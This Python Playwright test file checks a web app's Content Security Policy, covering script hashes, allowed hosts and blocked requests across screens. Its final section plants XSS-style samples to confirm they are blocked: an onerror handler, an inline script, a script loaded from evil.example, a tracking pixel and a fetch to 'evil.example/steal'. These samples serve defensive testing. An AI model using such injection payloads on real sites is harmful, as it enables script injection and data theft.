"""Content security policy (Dec 18, 2026, index.html and tools/csp-hash.mjs). Checks: the script fingerprint is up to date;
the policy stays strict (no inline or eval for scripts, no plugins, no base tag tricks); every outside address the app's code
uses is on the policy, so a change that adds a service without listing it fails here; and in Chromium, served over http on
127.0.0.1 with every outside address faked at its real name, every main screen opens with no blocked request, the listed
services pass, and planted code and a planted tracking image are blocked. Not covered here: the real Firebase, sign-in and
chart reader traffic (checked live in Nina's Chrome before merging)."""
import os, re, json, datetime, threading, functools, subprocess, http.server, socketserver
from playwright.sync_api import sync_playwright
HERE=os.path.dirname(os.path.abspath(__file__)); ROOT=os.path.abspath(os.path.join(HERE,'..'))
fails=0; checks=0
def ck(name,ok,detail=None):
    global fails,checks
    checks+=1
    if not ok: fails+=1; print('FAIL',name,'' if detail is None else str(detail)[:400])

HTML=open(os.path.join(ROOT,'index.html'),encoding='utf-8').read()
r=subprocess.run(['node',os.path.join(ROOT,'tools','csp-hash.mjs'),'--check'],capture_output=True,text=True)
ck('the script fingerprint is up to date (run node tools/csp-hash.mjs)',r.returncode==0,r.stderr or r.stdout)
m=re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]*)">',HTML)
ck('the policy tag is there',bool(m))
POL=m.group(1) if m else ''
D={p.split()[0]:p.split()[1:] for p in [x.strip() for x in POL.split(';')] if p}
ck('the policy comes before every script',m and HTML.index(m.group(0))<HTML.index('<script'))
sc=D.get('script-src',[])
ck('scripts: no inline, no eval, no wildcard, no whole site',not [t for t in sc if t in ("'unsafe-inline'","'unsafe-eval'","*","'self'","https:","data:","blob:","'unsafe-hashes'")],sc)
ck('scripts: exactly one fingerprint per inline script',len([t for t in sc if t.startswith("'sha256-")])==len(re.findall(r'<script(?![^>]*\bsrc=)[^>]*>',HTML)))
ck('no plugins, no base tag tricks',D.get('object-src')==["'none'"] and D.get('base-uri')==["'none'"])
ck('jsdelivr only for the chart reader files',all('cdn.jsdelivr.net' not in t or re.search(r'/npm/(tesseract\.js@v?5\.1\.1|tesseract\.js-core@v5\.1\.1|@tesseract\.js-data/eng)/$',t) for k in D for t in D[k]))

# Every outside address in the app's code must be on the policy. Links people tap (not loaded by the app) are listed here.
LINK_ONLY={'www.w3.org','policies.google.com','ninaprojects.github.io'}
code_hosts=set(re.findall(r'https?://([a-zA-Z0-9.-]+)',HTML.replace(POL,'')))-LINK_ONLY
pol_hosts=set(re.findall(r'(?:https|wss)://([a-zA-Z0-9.*-]+)',POL))
def listed(h): return any(h==p or (p.startswith('*.') and h.endswith(p[1:])) for p in pol_hosts)
missing=sorted(h for h in code_hosts if not listed(h))
ck('every outside address in the code is on the policy (add new services to it in the same PR)',not missing,missing)

# The browser
class Q(http.server.SimpleHTTPRequestHandler):
    def log_message(self,*a): pass
srv=socketserver.TCPServer(('127.0.0.1',0),functools.partial(Q,directory=ROOT)); PORT=srv.server_address[1]
threading.Thread(target=srv.serve_forever,daemon=True).start()
BASE=f'http://127.0.0.1:{PORT}'
STUB=r"""(function(){const store=window.__FB={};const snap=v=>({exists(){return v!=null;},val(){return v==null?null:v;}});
window.firebase={initializeApp(){},auth(){return{onAuthStateChanged(cb){setTimeout(()=>cb(null),0);return()=>{};},currentUser:null};},
database(){return{ref(path){return{once(){return Promise.resolve(snap(store[path]));},on(e,cb){setTimeout(()=>cb(snap(store[path])),0);},off(){},
set(v){store[path]=v;return Promise.resolve();},update(){return Promise.resolve();}};}};},messaging(){return{getToken(){return Promise.resolve(null);},onMessage(){}};}};})();"""
PNG=bytes.fromhex('89504e470d0a1a0a0000000d4948445200000001000000010806000000'+'1f15c4890000000d49444154789c6300010000050001'+'0d0a2db40000000049454e44ae426082')
INIT="""localStorage.setItem('h3-whoami','Nina');localStorage.setItem('h3c-prof-Nina',JSON.stringify({setup:true}));
window.__csp=[];document.addEventListener('securitypolicyviolation',e=>window.__csp.push(e.violatedDirective+' '+e.blockedURI));"""
seen=set()
def route(r):
    u=r.request.url; seen.add(re.sub(r'^(\w+://[^/]+).*',r'\1',u))
    if u.startswith(BASE): return r.continue_() if not u.endswith('sw.js') else r.abort()
    if 'gstatic.com/firebasejs' in u: return r.fulfill(status=200,content_type='application/javascript',body=STUB)
    if 'tesseract.min.js' in u: return r.fulfill(status=200,content_type='application/javascript',body='window.Tesseract={recognize(){return Promise.resolve({data:{text:""}})}};')
    if 'fonts.googleapis.com' in u: return r.fulfill(status=200,content_type='text/css',body='')
    if r.request.resource_type=='image': return r.fulfill(status=200,content_type='image/png',body=PNG)
    if r.request.resource_type in ('document','sub_frame'): return r.fulfill(status=200,content_type='text/html',body='<p>ok</p>')
    return r.fulfill(status=200,content_type='application/json',body='{}')
with sync_playwright() as pw:
    b=pw.chromium.launch()
    for w in (360,390,430):
        ctx=b.new_context(viewport={'width':w,'height':844}); p=ctx.new_page(); p.clock.install(time=datetime.datetime(2026,12,18,9,0,0))
        p.route('**/*',route); p.add_init_script(INIT); errs=[]; p.on('pageerror',lambda e: errs.append(str(e)))
        p.goto(BASE+'/index.html#today'); p.wait_for_selector('nav'); p.wait_for_timeout(700)
        ck(f'{w} the app script runs under the policy',p.evaluate("typeof render==='function' && !!document.querySelector('nav')"))
        for hsh in ['#today','#sky','#coven','#standings','#cover/x','#photos','#habits','#me','#news','#signin','#today']:
            p.evaluate(f"location.hash='{hsh}'"); p.wait_for_timeout(350)
        ck(f'{w} every main screen opens with nothing blocked',p.evaluate('window.__csp')==[],p.evaluate('window.__csp'))
        ck(f'{w} the brew file loads under the policy',p.evaluate("BREW_OK===true"))
        ck(f'{w} no page errors',not errs,errs)
        ctx.close()
    # Listed services pass, planted things are blocked
    ctx=b.new_context(viewport={'width':390,'height':844}); p=ctx.new_page(); p.route('**/*',route); p.add_init_script(INIT)
    p.goto(BASE+'/index.html#today'); p.wait_for_selector('nav'); p.wait_for_timeout(500)
    ok=p.evaluate("""async()=>{const add=(t,a)=>{const e=document.createElement(t);Object.assign(e,a);document.body.appendChild(e);return e;};
      add('img',{src:'https://i.scdn.co/image/ab67616d00001e02'});add('img',{src:'https://image.tmdb.org/t/p/w200/x.jpg'});
      add('img',{src:'https://books.google.com/books/content?id=x&printsec=frontcover&img=1'});add('iframe',{src:'https://open.spotify.com/embed/playlist/x'});
      try{await fetch('https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=1&longitude=1');}catch(e){}
      try{await fetch('https://spellcheck.nnirema.workers.dev/spotify?q=x');}catch(e){}
      try{await fetch('https://geocoding-api.open-meteo.com/v1/search?name=x');}catch(e){}
      try{await loadTesseract();}catch(e){}
      await new Promise(r=>setTimeout(r,500));return {csp:window.__csp.slice(),tess:!!window.Tesseract};}""")
    ck('cover art, the Spotify player, place lookups, media search and the chart reader all pass',ok['csp']==[] and ok['tess'],ok)
    bad=p.evaluate("""async()=>{window.__csp=[];window.__ran=0;
      const d=document.createElement('div');d.innerHTML='<img src="x" onerror="window.__ran=1">';document.body.appendChild(d);
      const s=document.createElement('script');s.textContent='window.__ran=2';document.body.appendChild(s);
      const s2=document.createElement('script');s2.src='https://evil.example/x.js';document.body.appendChild(s2);
      const i=document.createElement('img');i.src='https://evil.example/pixel.gif';document.body.appendChild(i);
      try{await fetch('https://evil.example/steal');}catch(e){}
      await new Promise(r=>setTimeout(r,500));return {ran:window.__ran,csp:window.__csp.slice()};}""")
    ck('planted code never runs',bad['ran']==0,bad)
    ck('planted script, tracking image and data leak are all blocked',
       sum('evil.example' in x for x in bad['csp'])>=3 and any(x.startswith('script-src') and 'inline' in x for x in bad['csp']),bad['csp'])
    ctx.close(); b.close()
srv.shutdown()
print(f't_csp.py: {checks} checks, {fails} failed')
